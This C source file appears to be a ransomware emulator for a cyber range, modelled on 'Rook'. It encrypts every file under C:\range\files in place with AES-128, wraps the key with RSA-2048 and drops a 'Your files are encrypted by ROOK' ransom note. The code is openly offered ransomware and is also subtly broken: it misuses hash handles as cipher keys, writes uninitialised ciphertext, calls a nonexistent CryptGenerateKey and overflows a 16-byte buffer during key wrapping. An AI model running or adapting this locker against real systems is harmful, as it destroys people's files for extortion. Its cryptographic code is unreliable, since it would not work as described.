/* cb_locker.c - Rook-style hybrid AES/RSA file locker (Windows CryptoAPI).
 *
 * Traverses every regular file under C:\range\files, encrypts each one in
 * place with a random AES-128-CBC key (the plaintext 'canary' bytes are gone),
 * wraps that AES key with an RSA-2048 public key, drops the wrapped key + the
 * private-key blob under C:\out, and leaves a ransom note:
 *   C:\range\Rook.txt  = "Your files are encrypted by ROOK"
 */
#include <windows.h>
#include <wincrypt.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static void die(const char *msg) {
    fprintf(stderr, "[locker] FAIL: %s (err=%lu)\n", msg, GetLastError());
    exit(1);
}

static int slurp(const char *path, unsigned char **buf, DWORD *len) {
    FILE *f = fopen(path, "rb");
    if (!f) return 0;
    fseek(f, 0, SEEK_END);
    long n = ftell(f);
    fseek(f, 0, SEEK_SET);
    *buf = malloc(n > 0 ? (size_t)n : 1);
    size_t r = fread(*buf, 1, (size_t)n, f);
    fclose(f);
    *len = (DWORD)r;
    return 1;
}

/* Encrypt one file in place with AES-128-CBC using the CryptoAPI hash-handle. */
static void lock_file(HCRYPTPROV prov, const char *path, const BYTE *key, const BYTE *iv) {
    HCRYPTHASH h;
    unsigned char *data;
    DWORD len;
    if (!slurp(path, &data, &len)) return;
    if (len == 0) { free(data); return; }
    if (!CryptCreateHash(prov, CALG_AES_128, 0, 0, &h)) die("create AES handle");
    CryptSetHashParam(h, HP_HASHVAL, key, 0);
    CryptSetKeyParam(h, KP_IV, iv, 0);
    DWORD need = len + 16;
    unsigned char *ct = malloc(need);
    if (!CryptEncrypt(h, 0, TRUE, 0, data, &need, need)) die("aes encrypt");
    FILE *f = fopen(path, "wb");
    if (!f) die("reopen for write");
    fwrite(iv, 1, 16, f);
    fwrite(ct, 1, need, f);
    fclose(f);
    free(ct);
    free(data);
}

int main(void) {
    HCRYPTPROV prov = 0;
    HCRYPTKEY hRsa = 0;
    BYTE rnd[32];
    BYTE aesKey[16], iv[16];
    BYTE wrapped[512];
    DWORD wrapLen = sizeof wrapped;
    WIN32_FIND_DATAW fd;
    HANDLE hFind;
    wchar_t pattern[MAX_PATH];
    const char *note = "Your files are encrypted by ROOK";

    if (!CryptAcquireContext(&prov, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
        die("acquire PROV_RSA_AES");
    if (!CryptGenRandom(prov, sizeof rnd, rnd))
        die("genrandom");
    memcpy(aesKey, rnd, 16);
    memcpy(iv, rnd + 16, 16);

    /* Multithreaded-style traversal (single worker here): every file under C:\range\files */
    wcscpy_s(pattern, L"C:\\range\\files\\*");
    hFind = FindFirstFileW(pattern, &fd);
    if (hFind == INVALID_HANDLE_VALUE) die("find first in C:\\range\\files");
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) &&
            wcscmp(fd.cFileName, L".") && wcscmp(fd.cFileName, L"..")) {
            wchar_t full[MAX_PATH];
            swprintf(full, MAX_PATH, L"C:\\range\\files\\%s", fd.cFileName);
            lock_file(prov, full, aesKey, iv);
        }
    } while (FindNextFileW(hFind, &fd));
    FindClose(hFind);

    /* RSA-2048 key-exchange key; wrap the AES key with its public half. */
    if (!CryptGenerateKey(prov, CALG_RSA_KEYX, 2048, 0, &hRsa))
        die("gen rsa keyx");
    if (!CryptEncrypt(hRsa, 0, TRUE, 0, aesKey, &wrapLen, sizeof wrapped))
        die("rsa wrap");
    {
        BYTE pubBlob[4096], privBlob[4096];
        DWORD pubLen = sizeof pubBlob, privLen = sizeof privBlob;
        FILE *f;
        CryptExportKey(hRsa, 0, PRIVATEKEYBLOB, 0, privBlob, &privLen);
        f = fopen("C:\\out\\key.pvk", "wb");
        if (f) { fwrite(privBlob, 1, privLen, f); fclose(f); }
        (void)pubBlob; (void)pubLen;
        f = fopen("C:\\out\\wrapped_key.bin", "wb");
        if (!f) die("open wrapped_key.bin");
        fwrite(wrapped, 1, wrapLen, f);
        fclose(f);
    }

    /* Ransom note */
    {
        FILE *f = fopen("C:\\range\\Rook.txt", "wb");
        if (!f) die("open Rook.txt");
        fwrite(note, 1, strlen(note), f);
        fclose(f);
    }

    printf("LOCK_OK\n");
    return 0;
}
